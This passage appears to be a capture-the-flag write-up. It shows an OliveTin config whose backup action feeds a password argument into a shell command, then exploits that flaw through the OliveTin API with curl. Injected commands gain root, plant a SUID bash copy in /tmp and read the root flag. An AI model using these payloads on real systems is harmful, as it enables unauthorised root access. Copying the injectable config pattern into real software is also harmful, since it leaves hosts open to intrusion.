  # then you can use either a python script or the `gpio` command.
  - title: Toggle GPIO light
    shell: gpioset gpiochip1 9=1
    icon: light

  # There are several built-in shortcuts for the `icon` option, but you
  # can also just specify any HTML, this includes any unicode character,
  # or a <img = "..." /> link to a custom icon.
  #
  # Docs: https://docs.olivetin.app/action_customization/icons.html
  #
  # Lots of people use OliveTin to easily execute ansible-playbooks. You
  # probably want a much longer timeout as well (so that ansible completes).
  #
  # Docs: https://docs.olivetin.app/action_examples/ansible.html
  - title: "Run Automation Playbook"
    icon: '&#129302;'
    shell: ansible-playbook -i /etc/hosts /root/myRepo/myPlaybook.yaml
    timeout: 120

  # The following actions are "dummy" actions, used in a Dashboard. As long as
  # you have these referenced in a dashboard, they will not show up in the
  # `actions` view.
  - title: Ping hypervisor1
    shell: echo "hypervisor1 online"

  - title: Ping hypervisor2
    shell: echo "hypervisor2 online"

  - title: Ping hypervisor3
    shell: echo "hypervisor3 online"

  - title: Ping hypervisor4
    shell: echo "hypervisor4 online"

  - title: "{{ server.name }} Wake on Lan"
    shell: echo "Sending Wake on LAN to {{ server.hostname }}"
    icon: <iconify-icon icon="carbon:awake"></iconify-icon>
    entity: server

  - title: "{{ server.name }} Power Off"
    shell: "echo 'Power Off Server: {{ server.hostname }}'"
    icon: <iconify-icon icon="carbon:flash-off"></iconify-icon>
    entity: server

  - title: "{{ server.name }} Print server name"
    shell: 'echo "Server name: {{ server.name }}"'
    entity: server

  - title: Ping All Servers
    shell: "echo 'Ping all servers'"
    icon: ping

  - title: Start {{ .CurrentEntity.Names }}
    icon: box
    shell: docker start {{ .CurrentEntity.Names }}
    entity: container
    triggers: ["Update container entity file"]

  - title: Stop {{ .CurrentEntity.Names }}
    icon: box
    shell: docker stop {{ .CurrentEntity.Names }}
    entity: container
    triggers: ["Update container entity file"]

  # Lastly, you can hide actions from the web UI, this is useful for creating
  # background helpers that execute only on startup or a cron, for updating
  # entity files.

  # - title: Update container entity file
  #   shell: 'docker ps -a --format json > /etc/OliveTin/entities/containers.json'
  #   hidden: true
  #   execOnStartup: true
  #   execOnCron: '*/1 * * * *'

# An entity is something that exists - a "thing", like a VM, or a Container
# is an entity. OliveTin allows you to then dynamically generate actions based
# around these entities.
#
# This is really useful if you want to generate wake on lan or poweroff actions
# for `server` entities, for example.
#
# A very popular use case that entities were designed for was for `container`
# entities - in a similar way you could generate `start`, `stop`, and `restart`
# container actions.
#
# Entities are just loaded fome files on disk, OliveTin will also watch these
# files for updates while OliveTin is running, and update entities.
#
# Entities can have properties defined in those files, and those can be used
# in your configuration as variables. For example; `container.status`,
# or `vm.hostname`.
#
# Docs: https://docs.olivetin.app/entities/intro.html
  - title: Backup Database
    id: backup_database
    icon: "⛁"
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
    popupOnStart: execution-dialog
    arguments:
      - name: db_user
        type: ascii_identifier
        default: backup_svc
      - name: db_pass
        type: password
      - name: db_name
        type: ascii_identifier
        default: production

entities:
  # YAML files are the default expected format, so you can use .yml or .yaml,
  # or even .txt, as long as the file contains valid a valid yaml LIST, then it
  # will load properly.
  #
  # Docs: https://docs.olivetin.app/entities/intro.html
  - file: entities/servers.yaml
    name: server

  - file: entities/containers.json
    name: container

# Dashboards are a way of taking actions from the default "actions" view, and
# organizing them into groups - either into folders, or fieldsets.
#
# The only way to properly use entities, are to use them with a `fieldset` on
# a dashboard.
#
# Docs: https://docs.olivetin.app/dashboards/intro.html
dashboards:
  # Top level items are dashboards.
  - title: My Servers
    contents:
      - title: All Servers
        type: fieldset
        contents:
          # The contents of a dashboard will try to look for an action with a
          # matching title IF the `contents: ` property is empty.
          - title: Ping All Servers

          # If you create an item with some "contents:", OliveTin will show that as
          # directory.
          - title: Hypervisors
            contents:
              - title: Ping hypervisor1
              - title: Ping hypervisor2
              - title: More hypervisors
                type: directory
                contents:
                  - title: Ping hypervisor3
                  - title: Ping hypervisor4

      # If you specify `type: fieldset` and some `contents`, it will show your
      # actions grouped together without a folder.
      - type: fieldset
        entity: server
        title: 'Server: {{ .CurrentEntity.hostname }}'
        contents:
          # By default OliveTin will look for an action with a matching title
          # and put it on the dashboard.
          #
          # Fieldsets  also support `type: display`, which can display arbitary
          # text. This is useful for displaying things like a container's state.
          - type: display
            title: |
              Hostname: <strong>{{ server.name }}</strong>
              IP Address: <strong>{{ server.ip }}</strong>

          # These are the actions (defined above) that we want on the dashboard.
          - title: '{{ server.name }} Wake on Lan'
          - title: '{{ server.name }} Power Off'

          - title: More Options
            type: directory
            contents:
              - title: '{{ server.name }} Print server name'

  # This is the second dashboard.
  - title: My Containers
    contents:
      - title: 'Container {{ .CurrentEntity.Names }} ({{ .CurrentEntity.Image }})'
        entity: container
        type: fieldset
        contents:
          - type: display
            title: |
              {{ container.RunningFor }} <br /><br /><strong>{{ container.State }}</strong>

          - title: 'Start {{ .CurrentEntity.Names }}'
          - title: 'Stop {{ .CurrentEntity.Names }}'


# Security - Authentication

# This setting effectively enables or disables guests. 
# If set to "true", then users will have to login to do anything.
authRequireGuestsToLogin: false

# This form of auth is the simplest to setup - just define users and passwords
# in the config. OliveTin also supports header-based auth, OAuth2,
# and JWT authentication which are documented separately.
#
# Docs: https://docs.olivetin.app/security/local.html
# 
# How to get a hashed password:
# Docs: https://docs.olivetin.app/security/local.html#_get_a_argon2id_hashed_password
authLocalUsers:
  enabled: true
#  users:
#    - username: alice
#      usergroup: admins
#      password: "$argon2id$v=19$m=65536,t=4,p=2$puyxA0s555TSFx7hnFLCXA$PyhLGpZtvpMMvc2DgMWkM8OJMKO55euwV5gm//1iwx4"

# Security - Access Control

# Policies affect the whole app (eg: ability to view the log list).
# Docs: https://docs.olivetin.app/security/acl.html
defaultPolicy:
  showDiagnostics: true
  showLogList: true

# Permissions affect actions (eg: ability to view a specific log).
# Docs: https://docs.olivetin.app/security/acl.html
defaultPermissions:
  view: true
  exec: true
  logs: true

# OliveTin uses access control lists to match up policy and permissions to users.
# Docs: https://docs.olivetin.app/security/acl.html
accessControlLists:
  - name: admin_acl
    matchUsergroups: ["admins"]
    policy:
      showDiagnostics: true
    permissions:
      view: true
      exec: true
      logs: true

# OliveTin contains many more configuration options not in this default config.
# Check out docs.olivetin.app for a setting if you feel like you're missing something.

  - title: Backup Database
    id: backup_database
```

The backup action used `backup_svc` as its default database username. The account itself was not the vulnerability; the exploitable condition was the unsafe handling of the password argument inside a shell command.

| Username   |
| ---------- |
| svc_backup |

The relevant authentication setting confirmed that users were not required to log in before invoking actions.

```shell
<--- CUT FOR BREVITY --->
# This setting effectively enables or disables guests. 
# If set to "true", then users will have to login to do anything.
authRequireGuestsToLogin: false
<--- CUT FOR BREVITY --->
```

A harmless proof of concept was submitted first. The password value `x' ; id ; #` transformed the intended shell command into three logical parts: `x'` completed the quoted password, the semicolon ended the `mysqldump` invocation, `id` executed as a separate command and `#` caused the shell to ignore the remaining database name and redirection. This allowed the vulnerability to be validated without making persistent changes to the host.

```shell
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"actionId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_pass","value":"x'\'' ; id ; #"},{"name":"db_name","value":"production"}]}' \
  http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait
```

The API response included the output of the injected command and confirmed that it ran as UID `0`, proving that the OliveTin action executed in the root context.

```shell
haris@enigma:~$ curl -s -X POST \
>   -H "Content-Type: application/json" \
< ; #"},{"name":"db_name","value":"production"}]}' \
<ivetin.api.v1.OliveTinApiService/StartActionAndWait
{"logEntry":{"datetimeStarted":"2026-06-27 20:32:00", "actionTitle":"Backup Database", "output":"mysqldump: [Warning] Using a password on the command line interface can be insecure.\nUsage: mysqldump [OPTIONS] database [tables]\nOR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]\nOR     mysqldump [OPTIONS] --all-databases [OPTIONS]\nFor more options, use mysqldump --help\nuid=0(root) gid=0(root) groups=0(root)\n", "timedOut":false, "exitCode":0, "user":"guest", "userClass":"", "actionIcon":"⛁", "tags":[], "executionTrackingId":"d1e38c77-59fb-46a5-abba-3fe145bac448", "datetimeFinished":"2026-06-27 20:32:00", "executionStarted":true, "executionFinished":true, "blocked":false, "datetimeIndex":"1", "canKill":false, "datetimeRateLimitExpires":"", "bindingId":"backup_database"}}
```

After validating the primitive, the injected command copied `/bin/bash` to `/tmp/rootbash` and set its owner SUID bit. A root-owned SUID executable runs with an effective user ID of `0` even when launched by an unprivileged account, providing a stable local privilege escalation mechanism without depending on a long-running reverse shell.

```shell
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"actionId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_pass","value":"x'\'' ; cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash ; #"},{"name":"db_name","value":"production"}]}' \
  http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait
```

The second API call completed successfully and created the privileged Bash copy.

```shell
haris@enigma:~$ curl -s -X POST \
>   -H "Content-Type: application/json" \
< ; #"},{"name":"db_name","value":"production"}]}' \
<ivetin.api.v1.OliveTinApiService/StartActionAndWait
{"logEntry":{"datetimeStarted":"2026-06-27 20:33:46", "actionTitle":"Backup Database", "output":"mysqldump: [Warning] Using a password on the command line interface can be insecure.\nUsage: mysqldump [OPTIONS] database [tables]\nOR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]\nOR     mysqldump [OPTIONS] --all-databases [OPTIONS]\nFor more options, use mysqldump --help\n", "timedOut":false, "exitCode":0, "user":"guest", "userClass":"", "actionIcon":"⛁", "tags":[], "executionTrackingId":"2a5141e6-1f7d-4aa8-b4d0-fca77dce0f3f", "datetimeFinished":"2026-06-27 20:33:46", "executionStarted":true, "executionFinished":true, "blocked":false, "datetimeIndex":"2", "canKill":false, "datetimeRateLimitExpires":"", "bindingId":"backup_database"}}
```

A listing of `/tmp` confirmed that `rootbash` was owned by `root` and had the SUID permission bit set, visible as the `s` character in the owner's execute position.

```shell
haris@enigma:~$ ls -la /tmp
total 1516
drwxrwxrwt 16 root root   36864 Jun 27 20:33 .
drwxr-xr-x 23 root root    4096 Jun 23 14:14 ..
drwxrwxrwt  2 root root    4096 Jun 27 19:01 .font-unix
drwxrwxrwt  2 root root    4096 Jun 27 19:01 .ICE-unix
-rwsr-xr-x  1 root root 1446024 Jun 27 20:33 rootbash
drwx------  2 root root    4096 Jun 27 19:01 snap-private-tmp
drwx------  3 root root    4096 Jun 27 19:01 systemd-private-34619ef161354576894baa2fb4b4c8b6-dovecot.service-ffWCLz
drwx------  3 root root    4096 Jun 27 19:58 systemd-private-34619ef161354576894baa2fb4b4c8b6-fwupd.service-NkbsqI
drwx------  3 root root    4096 Jun 27 19:01 systemd-private-34619ef161354576894baa2fb4b4c8b6-ModemManager.service-FJL7qz
drwx------  3 root root    4096 Jun 27 19:01 systemd-private-34619ef161354576894baa2fb4b4c8b6-polkit.service-UiDs7X
drwx------  3 root root    4096 Jun 27 19:01 systemd-private-34619ef161354576894baa2fb4b4c8b6-systemd-logind.service-2zAcTn
drwx------  3 root root    4096 Jun 27 19:01 systemd-private-34619ef161354576894baa2fb4b4c8b6-systemd-resolved.service-FK3qYp
drwx------  3 root root    4096 Jun 27 19:01 systemd-private-34619ef161354576894baa2fb4b4c8b6-systemd-timesyncd.service-lP2cJS
drwx------  3 root root    4096 Jun 27 19:58 systemd-private-34619ef161354576894baa2fb4b4c8b6-upower.service-gzoIuV
drwx------  2 root root    4096 Jun 27 19:02 vmware-root_772-2990547578
drwxrwxrwt  2 root root    4096 Jun 27 19:01 .X11-unix
drwxrwxrwt  2 root root    4096 Jun 27 19:01 .XIM-unix
```

Bash normally drops elevated effective privileges in several execution contexts. The `-p` option enabled privileged mode and preserved the effective UID inherited from the SUID file, resulting in an interactive root shell.

```shell
haris@enigma:~$ /tmp/rootbash -p
rootbash-5.2# 
```

## root.txt

With full administrative privileges obtained, the root flag could be retrieved.

```shell
rootbash-5.2# cat root.txt 
718bb13954bf9f96025183dd1bf0c902
```
